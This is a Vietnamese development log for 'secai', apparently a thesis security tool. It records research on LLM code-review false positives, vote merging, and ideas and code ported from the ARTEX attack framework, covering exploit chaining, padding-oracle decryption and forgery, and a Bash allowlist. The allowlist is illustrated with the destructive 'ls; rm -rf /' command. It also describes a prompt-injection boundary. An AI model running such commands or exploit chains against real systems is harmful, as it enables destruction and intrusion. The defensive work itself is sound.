**Cập nhật cùng ngày:** sau khi cân nhắc qua lại, quyết định cuối cùng là **vendor nguyên văn cả 79 file**, nhưng không tách thành cây riêng dưới `third_party/claude-red/Skills/` - để chúng trong `policies/claude_red_skills/` (cây dữ liệu của chính secai, cùng chỗ với ASVS/OSPS/SSDF/MCSB), chỉ giữ văn bản giấy phép MIT ở `third_party/claude-red/LICENSE` (đúng khuôn đã dùng cho `pr-agent`, `reviewdog`, `reviewbench`...). Chi tiết kỹ thuật và lý do ở `THIRD_PARTY_NOTICES.md` ("SnailSploit/Claude-Red, copied unmodified into secai's own data tree").

## 21. Vòng nghiên cứu cho RQ2 ở quy mô lớn: tìm cách giảm báo nhầm khi LLM review PR (2026-11-18)

Động lực: RQ2 vừa đo đủ 222/222 PR lần đầu (§4.4.3 `chuong4_ket_qua_thuc_nghiem.md`) cho thấy khi tăng quy mô, SAST+LLM
có precision *grounded* (0,49) và tỉ lệ báo nhầm trên PR sạch (0,32) **tệ hơn** SAST đơn thuần (0,53 / 0,21) - ngược
với ấn tượng "được cả hai" mà mẫu 40 ca nhỏ hơn từng gợi ý. Tìm xem có dự án/bài báo nào xử lý đúng vấn đề này (báo
nhầm của LLM review tăng ở quy mô lớn) mà secai chưa thử.

- **Cursor, blog kỹ thuật "Building Bugbot"** (cursor.com/blog/building-bugbot, 01/2026). Không phải mã nguồn/bài báo
  (chỉ blog của hãng, không cần giấy phép vì chỉ lấy ý tưởng) - theo blog, chạy **8 lượt review song song với thứ tự
  file/diff bị xáo trộn ngẫu nhiên rồi vote đa số**, họ gọi đây là một trong những cải tiến hiệu quả nhất để giảm báo
  nhầm trong review PR bằng LLM ở sản phẩm thật. secai hiện chỉ có một lượt phát hiện + một lượt phản chứng riêng cho
  từng comment (`--verify`), chưa có nhiều lượt PHÁT HIỆN độc lập rồi vote - đây là một cơ chế thật sự chưa thử, đúng
  hướng với vấn đề vừa đo được, nhưng tốn thêm ~N lần token nếu chạy N lượt. **Ứng viên tốt nhất để thử nghiệm**, ghi
  vào `docs/de_cuong.md` mục "chưa làm" làm hướng tiếp theo.
- **ZeroFalse** (arXiv:2510.02534) và **LLM4FPM** (arXiv:2411.03079v2) - đã xác minh là có thật (xem §3), nhưng cả hai
  cần hạ tầng mới (trích trace luồng dữ liệu, ngữ cảnh mã đầy đủ hơn mỗi finding) mà secai chưa có; phù hợp hơn để
  trích dẫn làm bối cảnh so sánh trong luận văn (ZeroFalse đạt F1 0,912 trên benchmark Java bằng kiến trúc gần giống
  secai) hơn là triển khai ngay.
- **SWR-Bench** (arXiv:2509.01494, "Assessing LLM Performance in Real-World Code Review Comment Generation") - không
  chuyên về bảo mật, nhưng kết luận chính của nó (precision, không phải recall, là nút thắt chính của review bằng
  LLM, và việc thiếu kiến thức riêng của từng dự án là nguyên nhân chính gây báo nhầm) khớp đúng với mẫu hình secai
  vừa đo được - đáng trích dẫn làm bằng chứng rằng đây là điểm yếu chung của LLM review, không phải lỗi riêng của secai.
- **Không tìm được** một lần đo LLM review PR nào khác ở quy mô đủ lớn (100+ ca) với số precision/FPR có thể so sánh
  trực tiếp với số của secai - các con số công khai dao động rất mạnh theo model/thiết lập (một blog hãng báo một
  model đạt recall 100% trên OWASP Benchmark, model khác chỉ 1,1%, kèm cảnh báo model có thể đã học thuộc benchmark
  đó) - đúng cảnh báo mà README của secai đã tự nêu về rủi ro này, không có nguồn mạnh hơn để trích.

## 22. Vòng nghiên cứu thứ chín: multi-vote, pentest agent benchmark, sinh PoC bằng LLM (2026-11-20)

Động lực: tính năng `--vote` (đề xuất ở §21, Bugbot-style) vừa được cài (`vote_merge`/`review_pr_voted` trong
`secai/pr_review.py`) và đang trong quá trình đo ở quy mô 222 PR (gặp bế tắc quota, xem `docs/changelog.md`
2026-11-20). Tìm xem có nghiên cứu mới nào (sau §21) nói rõ hơn về việc vote có thực sự chọn đúng không, có gì cho
RQ3 (sinh test bảo mật) và RQ5 (chế độ agent) chưa đo.

**Vote/ensemble cho LLM review - tín hiệu trái chiều, đáng ghi vào giới hạn của luận văn:**
- Tencent + Fudan, ICSE 2026 SEIP, arXiv:2601.18844 (đã xác minh, xem §3): majority-vote 3 lượt là một phần của tổ
  hợp đạt 94-98% loại báo nhầm trên hệ thống thật - **ủng hộ hướng vote**, nhưng không tách riêng đóng góp của vote.
- M. A. Ullah, A. Serwadda, arXiv:2602.18492 (02/2026, thí nghiệm chính trên text-to-SQL chứ không phải code review
  nói chung, cần đọc kỹ trước khi trích là bằng chứng cho code review): lập luận **đồng thuận tuyệt đối (unanimity)
  hợp lý hơn đa số** khi chi phí chấp nhận nhầm cao hơn chi phí từ chối nhầm - khớp đúng tình huống secai (RQ2 quy
  mô 222: SAST+LLM báo nhầm trên PR sạch 0,32 so với SAST 0,21, tệ hơn). Vote đồng thuận còn chống được lỗi *tương
  quan* giữa các lượt (judge error correlated) mà vote đa số không chống được, nếu các lượt dùng cùng model/cùng
  thiên kiến.
- Bài blog kỹ thuật và một thực nghiệm cá nhân (DEV Community, chạy model 7B 51 lần, không phải nghiên cứu có bình
  duyệt) cảnh báo ngược: vote đa số có thể chọn cái "được lặp lại nhiều" (persistence) thay vì cái đúng, và hạ
  ngưỡng quá cao làm mất đúng những lỗi hiếm/khó mà chỉ vài lượt bắt được.

  **Đề xuất cụ thể, chi phí rẻ (hạ tầng đã có sẵn, không cần code mới):** `vote_merge()`/`review_pr_voted()` đã nhận
  tham số `quorum` độc lập với `votes` (mặc định `votes // 2 + 1` = đa số) nhưng CLI (`secai pr --vote N`) chưa
  cho đặt `quorum` khác đa số. Một thử nghiệm rẻ là so sánh `--vote 3` quorum=2 (đa số, đang đo) với quorum=3 (đồng
  thuận tuyệt đối) trên **cùng mẫu 40 ca** đã có (seed 7) - không cần lượt phát hiện mới nếu giữ lại dữ liệu thô của
  3 lượt độc lập mỗi ca (hiện `review_pr_voted` chỉ trả về kết quả đã hợp nhất, cần sửa nhỏ để log riêng từng lượt
  rồi hợp nhất lại ngoại tuyến với quorum khác nhau - **rẻ hơn chạy lại vote vì không tốn thêm lượt gọi LLM nào**).
  Ghi vào `docs/de_cuong.md` mục "chưa làm" làm hướng tiếp theo cho RQ2.

**RQ3 (sinh test bảo mật) - cảnh báo và đối chứng cho kết quả 4/8 hợp lệ đã đo (2026-11-19):**
- CyberGym, arXiv:2506.02548: cùng phương pháp xác nhận secai đã dùng - PoC/test được chạy thật trên bản TRƯỚC và
  SAU khi vá để xác nhận tái hiện được lỗi - **đối chứng độc lập ủng hộ cách đo của secai** (không phải tự nghĩ ra
  cách làm lạ).
- PoC-Gym, arXiv:2602.04165 ("I Can't Believe It's Not a Valid Exploit"): cảnh báo tỉ lệ thành công của PoC do LLM
  sinh dễ bị thổi phồng theo cách đo không chặt - **lý do thêm để giữ nguyên bước xác nhận chạy thật** (không tin
  riêng LLM tự phán) mà secai đã làm, và để không diễn giải quá tay con số 4/8 (2026-11-19) là "validity 50%" nói
  chung mà không nêu rõ cỡ mẫu (1 project, 1 lần chạy).
- Nghiên cứu web-PoC khác (arXiv:2510.10148) báo tỉ lệ PoC thật chạy được 8-34% tùy giai đoạn công bố CVE - cùng cỡ
  với 4/8 = 50% secai đo được (cao hơn, nhưng khác benchmark/khác model, không so trực tiếp được).

**RQ5 (chế độ agent) - benchmark ứng viên khi đo, chưa triển khai:**
- AutoPenBench (arXiv:2410.03225, có mã nguồn): 33 tác vụ trong Docker, đo theo mốc (milestone) thay vì nhị phân
  thành công/thất bại - cách đo milestone có thể mượn cho RQ5 thay vì chỉ "tìm được N lỗi".
  Phát hiện chính của họ (đáng trích): agent tự động hoàn toàn bị giới hạn chủ yếu vì **độ ngẫu nhiên của LLM làm
  giảm độ tin cậy**, bản có người hỗ trợ tốt hơn hẳn - cùng hướng với lo ngại "agent mode chưa đo được" của secai.
- "Decoupled Web Penetration Testing Benchmark" (2026): tách riêng phát hiện lỗ hổng khỏi khai thác bằng cách gài
  lỗi có đáp án chuẩn - gần với cách `vuln_shop` của secai đã làm (lỗi gài sẵn), có thể là nguồn so sánh khi RQ5 đo.
  Số liệu trên trang này là tự công bố, chưa đối chiếu bài gốc.
- Không tìm được công cụ pentest agent mã nguồn mở nào cưỡng chế phạm vi bằng mã (allowlist tầng mạng/công cụ) kết
  hợp với xác nhận PoC chạy thật kiểu CyberGym - đúng điểm khác biệt đã ghi ở mục 2, vẫn đúng ở vòng tìm này.

**Không xác minh được** (chỉ qua tóm tắt bên thứ ba, chưa đọc bài gốc): tỉ lệ 94-98% của Tencent (nguồn tóm tắt
khác nhau ghi số hơi khác nhau); kết quả chính xác của arXiv:2602.18492 (thí nghiệm chính là text-to-SQL, không
phải code review bảo mật - cẩn thận khi trích làm bằng chứng trực tiếp); các con số tự công bố của Argus/Pensar Apex
(vendor benchmark, chưa đọc mã).

## 23. Vòng nghiên cứu thứ mười: đọc mã thật và tích hợp trực tiếp (2026-11-20)

Khác các vòng trước (chỉ đọc ý tưởng rồi viết lại), vòng này **clone và đọc mã nguồn thật** (không tin suông các
mục đã ghi ở §17 từ vòng 2026-11-04, vì đó có thể đã lỗi thời hoặc ghi nhầm), xác minh lại license bằng file
`LICENSE` thật trong repo đã clone, rồi tích hợp trực tiếp vào secai.

**Đã xác minh lại và tích hợp:**

- **anthropics/defending-code-reference-harness** (Apache-2.0, xác nhận file `LICENSE` thật, commit `d3bea6b`,
  2026-08-06) - repo có thật, không phải agent trước bịa ra. `.claude/skills/triage/SKILL.md` mục "3c. Tally
  votes" mô tả rõ: khi N lượt verifier độc lập không đạt đa số (hòa, hoặc đa số là CANNOT_VERIFY), đây là một
  **quyết định chính sách tường minh**, không âm thầm loại bỏ - ba lựa chọn `precision` (loại, mặc định), `recall`
  (giữ, đánh dấu `needs_manual_test`), `ask` (hỏi người dùng). Đây là prompt/markdown cho Claude Code tự thực thi,
  không phải mã Python chạy được, nên **không có gì để chép nguyên văn** - chỉ ý tưởng (chính sách tường minh cho
  trường hợp biên) được viết lại cho đúng hình dạng vote của secai (nhóm comment được bao nhiêu lượt xác nhận,
  khác hẳn tally TRUE/FALSE/CANNOT_VERIFY trên một ứng viên đã định danh sẵn của họ).
  **Đã tích hợp:** `vote_merge()` trong [`secai/pr_review.py`](../secai/pr_review.py) có thêm tham số
  `near_miss_policy: str = "precision"` - **hành vi mặc định giữ nguyên y hệt trước đây** (mọi test cũ vẫn pass
  không sửa); khi set `"recall"`, một ứng viên thiếu đúng 1 phiếu để đạt quorum được giữ lại thay vì loại, đánh dấu
  rõ trong nội dung comment (`"(near-miss vote, kept under recall policy) ..."`). Lộ ra CLI qua `--vote-near-miss
  {precision,recall}`. Chính sách `"ask"` (hỏi người dùng giữa chừng) **chưa làm** - không hợp với harness đo hàng
  loạt (`eval/run_pr_eval.py`) chạy không tương tác. Test: `tests/test_pr_tiering.py`
  (`test_vote_merge_near_miss_policy_*`, 4 ca mới).
  **Lưu ý quan trọng cho luận văn:** tham số này CHƯA được đo trên model thật (chỉ có unit test với dữ liệu giả
  định) - trước khi dùng `--vote-near-miss recall` cho bất kỳ số liệu nào, phải đo trên cùng mẫu đã có (40 ca, seed
  7) để biết nó đổi precision/recall/FPR bao nhiêu, giống cách `--vote` tự nó được đo ở §21 trước khi dùng cho báo
  cáo.

- **Lazarus-AI/clearwing** (MIT, xác nhận file `LICENSE` thật, (c) 2026 Eric Hartford, commit `975c23d`,
  2026-11-05) - repo có thật, và mục "tìm biến thể" mà §17 ghi là đúng thật (không phải agent trước bịa), nằm ở
  `clearwing/sourcehunt/variant_loop.py` ("Variant Hunter Loop", xác nhận qua test
  `tests/test_knowledge_source_entities.py::test_variant_finding_links_to_parent` và cạnh đồ thị tri thức
  `VARIANT_OF`). Cơ chế: với mỗi finding đã xác nhận, nhờ model sinh MỘT regex rẻ + một câu mô tả ngữ nghĩa, rồi
  grep toàn bộ mã nguồn tìm chỗ khớp cấu trúc (loại trừ đúng file:dòng của finding gốc), đưa mỗi chỗ khớp trở lại
  pool làm giả thuyết mới ("một mẫu tương tự vừa được xác nhận tại X:Y, kiểm xem chỗ này có cùng lỗi không").
  **Đã tích hợp:** module mới [`secai/variant_search.py`](../secai/variant_search.py)
  (`generate_pattern`/`search_variants`/`find_variants`) - viết lại hoàn toàn bằng phong cách secai, dùng
  `code_scan.iter_source_files` có sẵn thay vì tự viết lại `os.walk`/danh sách thư mục bỏ qua của clearwing (tránh
  trùng lặp, đúng nguyên tắc không hardcode/không viết lại cái đã có); không chép dòng mã nào của clearwing. Kết
  quả `find_variants()` là các `Finding` MỚI, CHƯA xác minh (`verdict=None`) - module chỉ đề xuất chỗ cần xem lại,
  không tự kết luận gì. Test: `tests/test_variant_search.py` (8 ca, LLM giả lập qua `FakeLLM.structured()`).
  **Chưa nối vào pipeline**: chưa có cờ CLI nào gọi `find_variants()` (vd. `secai review --variants`, chạy một lần
  cho mỗi finding `true_positive` sau triage) - để lại làm hướng tiếp theo, vì nối vào `code_scan.py`/`review`
  đang là pipeline được đo thật (`eval/evaluate.py`), rủi ro đổi hành vi đo hiện tại nếu làm vội trong lúc không
  review kỹ toàn bộ luồng triage.

**Quyết định không tích hợp sâu hơn (ghi lại để không lặp lại công sức tìm hiểu):**
- Mô hình trạng thái 4 mức `reportable`/`suppressed`/`not_applicable`/`deferred` của **openai/codex-security**
  (Apache-2.0, xác nhận file `LICENSE` thật, commit `9b7b90c`, lấy từ `sdk/typescript/docs/sdk.md` và
  `cli-skills.test.ts`, TypeScript không phải Python) có thật, đúng như §17 đã ghi. Không tích hợp vào
  `Finding.verdict` của secai (hiện là `true_positive`/`false_positive`/`uncertain`) trong vòng này vì đây là
  thay đổi schema lan rộng (ảnh hưởng `report.py`, `eval/evaluate.py`, `store.py`, web UI...), rủi ro cao hơn giá
  trị thêm được so với 2 mục trên - cần một phiên riêng, đọc kỹ toàn bộ nơi `verdict` được dùng trước khi đổi.

## 24. ARTEX (module 5): từ một công cụ tấn công thật, chỉ lấy ý tưởng về chuỗi artifact, 2026-11-28

ARTEX (BaaRai/ARTEX, AGPL-3.0) là một framework pentest đa agent viết bằng Go, đang bị tội phạm mạng dùng thật
(Microsoft/CrowdStrike ghi nhận nhóm Storm-3358) — khác hẳn nhóm dự án ở mục 1-23, vốn đều là công cụ phân tích
tĩnh hoặc review. secai cố tình không mô phỏng lại framework này: đây là đồ án về công cụ phòng thủ (xem "Phạm
vi của module 5" trong README.md), không phải một nền tảng pentest tự động đa mục tiêu.

**Đã đọc** (clone cạn vào thư mục tạm, chỉ đọc, không chạy): `README.md`, `docs/ARCHITECTURE.md`, `RSI.md`, và
một phần `agent/finding_workflow.go`, `agent/coverage_ledger.go`, `guard/` để hiểu cách các mảnh khớp nhau.

**Kiến trúc đáng chú ý:**
- Hai đồ thị nối bằng anchor: asset graph (dùng chung giữa các task, "cái gì tồn tại") và exploration graph
  (riêng từng task, "đã thử gì, ra gì, vì sao") — `exploration_anchors(node_id, asset_id)` trả lời được cả hai
  chiều: intent này chạm tài sản nào, tài sản này đã được test bằng intent nào.
- Coverage ledger bắt buộc: muốn tuyên bố "đã duyệt hết route" phải nộp bằng chứng route đã quét hết (wordlist,
  tham số, method matrix) — **secai đã có cơ chế tương đương từ trước** (`CoverageEntry`, `record_coverage`,
  đọc README mục 5b, "coverage ledger"), không phải thứ mới học từ ARTEX.
- Worker tìm được trong transcript của worker khác, và planner giữ một todolist nhiều bước xuyên các lần thức
  dậy — đây là phần ARTEX thật sự khác secai: một fact một bước tạo ra (token giả mạo, khóa đã bẻ) vẫn neo lại
  trong đồ thị, bước sau dùng lại được, thay vì mất đi ngay sau lần kiểm tra tìm ra nó.
- `RSI.md`: hợp đồng cho việc tự cải thiện prompt — live task chỉ đề xuất, benchmark giữ-lại mới được duyệt,
  cổng và kiểm tra phạm vi nằm ngoài không gian tìm kiếm, chủ dự án duyệt từng lần. Không áp dụng trực tiếp
  (secai chưa có vòng tự cải thiện prompt), nhưng là tài liệu tham khảo tốt nếu làm việc đó sau này.

**Đã áp dụng, chỉ ý tưởng, hẹp hơn nhiều so với ARTEX:** `OracleResult.artifact` (secai/oracles.py) +
`ScanFinding.chained_from` (secai/models.py) — một oracle `confirmed` tạo ra thứ tái dùng được (hiện chỉ
`jwt_weak_key_forgery`) thì trả nó ra, agent có thể tự gửi đúng artifact đó tới một entry point KHÁC để chứng
minh tác động thật, nối qua `chained_from`; `scan_gate` từ chối một `chained_from` không trỏ đúng một oracle đã
`confirmed`. Không có planner, không có todolist, không có mục tiêu nhiều tầng, không mở rộng quyền ra ngoài
sandbox `--internal` secai đã dựng — xem docs/changelog.md (2026-11-28) và THIRD_PARTY_NOTICES.md. **Chưa đo**
bằng agent thật.

**Cố tình không lấy:** mitmproxy ghi traffic làm bằng chứng dùng chung — secai đã có `requests.log`/
`responses.jsonl` làm việc tương đương, quy mô nhỏ hơn nhiều (một target dùng-một-lần, không phải hạ tầng nhiều
task/nhiều công ty); vòng lặp planner/worker nhiều goroutine song song cho nhiều task cùng lúc — ngoài phạm vi
một lần `secai scan` nhắm một target; toàn bộ lớp UI/MCP/skills thương mại hoá của ARTEX.

## 25. ARTEX, vòng hai: dual graph thật + mở chuỗi sang mass_assignment/cross_identity_write, 2026-11-28

Người dùng yêu cầu đi xa hơn §24 ("làm hết tất cả của ARTEX về một branch mới, xem xét merge sau"), và nói rõ
đừng tự giới hạn theo README/md cũ vì hướng có thể đổi — ghi lại ở đây để không quên tại sao một số thứ VẪN
không lấy, không phải vì quên mà vì có lý do kỹ thuật cụ thể (số liệu bên dưới), để lần sau xem lại nhanh hơn.

**Đã thêm (branch `feat/module5-attack-chain-credential-reuse`, chưa merge):**
- `secai/exploration_graph.py`: dual graph thật, không phải chỉ dữ liệu phẳng. Khác ARTEX ở điểm cốt lõi: đồ
  thị ARTEX do AGENT tự xây từng node qua tool call; đồ thị secai do CODE dựng lại SAU khi scan xong, từ dữ
  liệu đã được xác minh độc lập (`http.oracle_results`, `report.coverage`, `report.findings` — đều đã qua
  `scan_gate`/`keep_cited`) — đúng kỷ luật "code quyết định, không phải model" mà oracle đã áp dụng, chỉ áp
  dụng tiếp cho một loại output mới. Render bằng Mermaid trong `report.scan_markdown` (mục mới "## Exploration
  graph"), cùng quy ước với `dfd_mermaid` đã có (module 3). 9 test (`tests/test_exploration_graph.py`).
- Mở rộng `chained_from`/`artifact` sang `mass_assignment` và `cross_identity_write`: cơ chế tái dùng ở đây
  khác JWT — không phải mint token mới, mà identity ĐÃ ĐƯỢC NÂNG QUYỀN (tài khoản seed có sẵn, agent vốn đã
  đăng nhập được) có thể dùng tiếp cho request sau, miễn phí (cookie jar đã giữ sẵn). Đổi 1 dòng prompt +
  4 dòng code mỗi oracle, không đụng logic xác nhận. Test mở rộng trong `tests/test_oracles.py`.

**Sửa lại quyết định "cố tình không làm" ở trên (2026-11-28, cùng ngày, sau khi người dùng nói rõ muốn làm cả
kiến trúc, không chỉ ý tưởng hẹp):** giải mã/giả mạo đầy đủ kiểu Vaudenay cho `padding_oracle` **đã làm**
(`secai/oracles.py`: `_vaudenay_decrypt_block`/`_vaudenay_decrypt`/`_vaudenay_forge`, thuật toán công khai của
Vaudenay 2002 "Security Flaws Induced by CBC Padding", không lấy từ ARTEX hay bất kỳ repo nào — không oracle
nào trong ARTEX làm việc này, bản thân Artex cũng không mô tả nó, đây là tự mở rộng oracle đã có theo đúng
hướng ý tưởng "artifact tái dùng được"). Lý do chi phí request ghi ở bản trước (~128/byte × 16 byte/block ×
n block) vẫn đúng về con số, nhưng giải pháp là **cờ opt-in tường minh + ngân sách riêng
(`full_decrypt`/`forge_plaintext`/`max_oracle_requests`, mặc định 4096, trần 20000)**, không tiêu từ ngân sách
mặc định của cả scan trừ khi agent/người dùng chủ động xin — không phá nguyên tắc "giới hạn cứng", chỉ làm cho
giới hạn đó tường minh ở đúng chỗ tốn kém. Hết ngân sách giữa chừng trả về phần đã giải mã thật (hậu tố, không
đoán phần đầu bị thiếu) chứ không báo sai; giả mạo (forge) hết ngân sách thì không trả gì thay vì trả giá trị
sai (mỗi block phụ thuộc block sau nó, không thể "đúng một phần"). 19 test (`tests/test_padding_oracle_vaudenay.py`),
dùng cipher khối XOR có khoá làm vật thế thân để kiểm thuật toán (thuật toán này vốn không cần biết cipher thật
— đó chính là lý do tấn công hoạt động — nên không cần cài AES thật để kiểm code đúng).

**Retester cho module 5b cũng đã làm** (`secai/retester.py`, `secai scan --agent --fixed FIXED_DIR`): ý tưởng
từ vai `retester` của ARTEX (chạy lại finding, ghi Still reproducible/Fixed/Cannot confirm) - không phải cơ chế
của nó (chưa đọc đủ kỹ để biết chính xác cách nó làm); bản viết lại ở đây gửi lại đúng CHUỖI request một finding
đã trích dẫn (không chỉ request cuối — hầu hết finding của secai chứng minh một lần GHI có hiệu lực, nên phải
làm lại cả ghi lẫn đọc trên target mới, target cũ chưa từng thấy lần ghi gốc), theo thứ tự, với đúng
method/body/form-encoding/cookie-override/raw-bytes gốc (`TargetHTTP.record` giờ giữ thêm `as_form`/`cookie`/
`raw`/`content_type` trên mỗi spec, trước đây không giữ — sửa nhỏ, không đổi hành vi test cũ), nhắm vào một
instance hộp cô lập HOÀN TOÀN MỚI của bản đã vá, rồi kiểm `evidence_quote` còn xuất hiện hay không. **Giới hạn
nói rõ:** chỉ retest được finding có `evidence_quote` khác rỗng; finding chỉ được oracle xác nhận mà không có
quote (run_oracle tự nhận "no quote needed") thì đánh dấu `cannot_confirm` kèm lý do, không đoán — chạy lại
đúng lời gọi oracle gốc cần toàn bộ tham số riêng của từng loại oracle (field/marker/claims/cookie_name...),
hiện chưa lưu ở đâu cả, để lại cho vòng sau nếu cần. Đo thật qua Docker với đúng cặp `samples/vuln_shop`/
`vuln_shop_fixed` có sẵn: finding mass_assignment đã vá (V16, allowlist field) → `fixed`; finding không liên
quan tới bản vá đó → `still_reproducible`; finding không quote → `cannot_confirm` đúng lý do; lead chưa xác
nhận → không đụng tới. 1 test Docker thật (`tests/test_retester.py`). **Chưa đo bằng agent thật** (test hiện
tại tự tay dựng request, chưa chạy `secai scan --agent --fixed` nguyên vẹn qua CLI với model thật).

**Planner/worker tách vai + todolist bền cũng đã làm** (`secai scan --agent --planner`, opt-in - đường `--agent`
một vòng lặp liên tục mặc định, đã đo có tiến bộ thật ở vòng ba, giữ nguyên không đổi) - phần kiến trúc gần
nhất với ý "tấn công nhiều bước" người dùng muốn từ đầu cuộc trò chuyện này. Khác ARTEX ở quy mô: một process,
một `TargetHTTP` dùng chung, planner và worker gọi tuần tự (không phải nhiều goroutine song song nhiều task),
todolist là một list Python do CODE giữ (không phải planner tự khai lại đúng mỗi round, tránh lệch giữa lời
planner nói và việc thật đã làm). Planner là một lời gọi `structured()` trực tiếp, không tool - mỗi round đọc
attack-surface map + mọi fact/finding/coverage đã có + todolist đang chạy, trả 0-4 intent mới hoặc `done=true`;
mỗi intent giao cho một worker (vòng lặp tool có giới hạn riêng, dùng lại NGUYÊN `run_oracle`/`http_request`
và cả kỷ luật chứng minh của `AGENT_SCAN_SYSTEM` - tách thành hằng `PROOF_DISCIPLINE` dùng chung, không chép
lại để hai prompt không trôi lệch). Ngân sách dùng chung đúng cơ chế đã có cho `secai all --agent`
(`Budget`/`BudgetExhausted`, không phải cơ chế mới).

**Phát hiện khi viết test, sửa luôn:** một worker bị kẹt (hết step/lặp gọi giống hệt quá số cho phép mà vẫn
không submit) tự ném `AgentError` (một `LLMError`) - trước khi sửa, lỗi này sẽ làm SẬP TOÀN BỘ scan, mất sạch
kết quả mọi worker trước đó đã làm xong. Giờ bắt `LLMError` quanh mỗi worker, dừng dispatch tiếp thay vì sập,
intent đang kẹt ở lại `pending` trong todolist (trung thực, không giấu).

5 test Docker thật (`tests/test_agent_scan_planned.py`), LLM kịch bản cho cả lời gọi planner lẫn hội thoại
worker, chạy thật qua `samples/vuln_shop`: dispatch 1 intent → gộp đúng finding → dừng khi planner báo done;
worker không tìm gì vẫn ghi coverage sạch (không đọc là "chưa xem"); hết ngân sách request giữa round → không
dispatch round sau, không sập, ghi "stopped early" trong report; + 1 test render markdown không cần Docker.
**Chưa đo bằng model thật** - câu hỏi planner/worker có thực sự tìm sâu/nhiều hơn một vòng lặp liên tục hay
không vẫn bỏ ngỏ, đây là câu hỏi nghiên cứu thật, không phải chi tiết kỹ thuật còn thiếu.

**Vẫn cố tình KHÔNG làm, có lý do, không phải quên:**
- **Noise governor / low-and-slow pacing**: mục đích của ARTEX là né WAF/rate-limit của HỆ THỐNG NGƯỜI KHÁC
  trong một bài test thật. Target của secai luôn là app do chính secai dựng trong hộp cô lập, không có WAF nào
  để né, không có ai để tránh bị phát hiện — đây sẽ là công cụ evasion không có mục đích hợp pháp trong ngữ
  cảnh này, không phải thiếu tính năng.
- **Cổng chờ người duyệt qua UI, pin theo dial-time, ScopeSentry sync, MCP/browser extension/notify channel**:
  tất cả giả định một server chạy liên tục nhiều task/nhiều công ty có UI thật; secai là CLI chạy một lần một
  target. Không có chỗ để các cơ chế này gắn vào mà không xây cả một lớp server mới — ngoài phạm vi một vòng
  nghiên cứu.
- **`RSI.md`'s Loop C (tự cải thiện prompt)**: secai chưa có vòng benchmark giữ-lại tách khỏi live run để làm
  điều kiện "live task chỉ đề xuất, benchmark mới được duyệt" mà tài liệu đó đòi hỏi — chưa đủ hạ tầng đo để
  làm an toàn, không phải không muốn.
- **Nonce-tagged untrusted-output boundary (ADR-001 của ARTEX)**: secai đã có `wrap_artifact`
  (`secai/llm.py`) vô hiệu hoá MỌI chuỗi `<artifact`/`</artifact` xuất hiện trong nội dung không tin cậy bằng
  regex (chèn ký tự rộng-không, `_ARTIFACT_TAG`), không chỉ dựa vào model nhận ra một nonce ngẫu nhiên — đây
  là một cách hiện thực hoá CÙNG ý tưởng (ranh giới dữ liệu/chỉ thị) chặt hơn một nonce (cấu trúc không thể bị
  giả mạo, không phụ thuộc việc model có "nhớ" đúng nonce hay không). Không cần thêm.

## 26. secai chuyển AGPL-3.0, lần đầu port CODE THẬT từ ARTEX: `secai/argv_rules.py`, 2026-11-29

Người dùng muốn "copy dần hết Artex" — vượt quá những gì giấy phép trước đó cho phép (ARTEX là AGPL-3.0, secai
TRƯỚC NGÀY NÀY chưa có giấy phép nào — mặc định toàn quyền tác giả, nghĩa là port code thật, dù viết lại từ Go
sang Python, vẫn là tác phẩm phái sinh và không có cơ sở pháp lý để làm). Đã dừng lại hỏi rõ (không tự quyết
một việc khó đảo ngược), giải thích AGPL-3.0 nghĩa là gì (copyleft theo mạng: ai chạy secai như dịch vụ mạng
cũng phải được cấp mã nguồn đầy đủ) và hệ quả thật (không ảnh hưởng nếu không có kế hoạch thương mại hoá/đóng
kín). Người dùng xác nhận không thương mại hoá → thêm `LICENSE` (văn bản AGPL-3.0 chính thức, Copyright (C)
2026 DuyPhuc-hust). Từ đây trở đi, port CODE/logic thật từ ARTEX hợp pháp; mọi thứ nhận trước ngày này
(§24-25) vẫn giữ nguyên trạng thái "chỉ ý tưởng, tự viết lại", không đổi ngược.

**Đã port:** `secai/argv_rules.py` ← `intercept/argv.go` của ARTEX (bản thân ARTEX ghi "a port of cyberstrike's
BashArity" — tức đây là lần port thứ ba liên tiếp của cùng một thuật toán, qua 3 dự án). Cơ chế: suy ra
"argv-prefix" (chương trình + subcommand) của MỘT lệnh Bash đơn giản, literal, chưa mở rộng — từ chối mọi hình
dạng khác (list, pipeline, subshell, chạy nền, redirect, gán biến tiền tố, chương trình wrapper, mọi kiểu
expansion/substitution) — để `ls -la` khớp luật `["ls"]` nhưng `ls; rm -rf /` thì không, dù bắt đầu bằng "ls".
ARTEX dùng parser AST Bash thật (`mvdan.cc/sh/v3/syntax`, Go); Python không có thư viện tương đương chín muồi
nên viết lại bằng bộ quét ký tự tay — **bảo thủ hơn khi không chắc** (từ chối thay vì đoán), ghi rõ trong
docstring file ("Known divergences from ARTEX") thay vì ngầm nhận là tương đương 100%.

**Kiểm bằng chính đặc tả của ARTEX**, không phải tự nghĩ ra test: dịch nguyên văn toàn bộ
`intercept/argv_test.go` (bảng arity, các ca chấp nhận/từ chối, background, redirect, gán biến tiền tố,
wrapper, "parse-lỗi-là-không-khớp-không-phải-lỗi", khớp luật, kiểm pattern) sang
`tests/test_argv_rules.py` — 92 ca, **pass ngay lần viết đầu** vì đã lần theo logic Go thủ công trước khi gõ
Python, không đoán rồi sửa.

**Dùng để làm gì:** nối vào `--shell` của secai (`secai scan --agent --shell --shell-allow '["cat"]' ...`) —
một lớp giới hạn ĐỘC LẬP THỨ HAI bên trong sandbox, bên cạnh (không thay thế) ranh giới container `--internal`/
cap-dropped/read-only đã có. Không set `--shell-allow` thì hành vi y hệt trước đây — chỉ THU HẸP quyền, không
bao giờ MỞ RỘNG. 4 test mới không cần Docker (mock `run_bounded`), xác nhận lệnh bị chặn TRƯỚC KHI chạm tới
việc thực thi thật.

Suite đầy đủ xanh sau khi đổi giấy phép + thêm module: 1263 passed (nhanh) + 19 passed (Docker) — không hồi
quy ở bất kỳ test nào đã có từ trước.

**Phần CHƯA port** của cùng hệ thống (để vòng sau, không phải quên): `intercept/argv_compound.go` (1156 dòng) —
mô hình allow/deny/ask ba mức và việc kiểm deny/ask-rule bên trong TỪNG lệnh con của một lệnh ghép (pipeline,
list, wrapper như `find -exec`/`xargs`). secai hiện chỉ có allow đơn (khớp thì cho, không khớp thì từ chối toàn
bộ) — đơn giản hơn nhưng AN TOÀN HƠN theo hướng bảo thủ (từ chối nhiều hơn, không bao giờ cho qua nhầm), đúng
tinh thần "Known divergences" đã ghi ở trên.

**Port thứ hai, cùng ngày: `secai/finding_fingerprint.py` ← `agent/finding_fingerprint.go`.** Ý tưởng (fingerprint
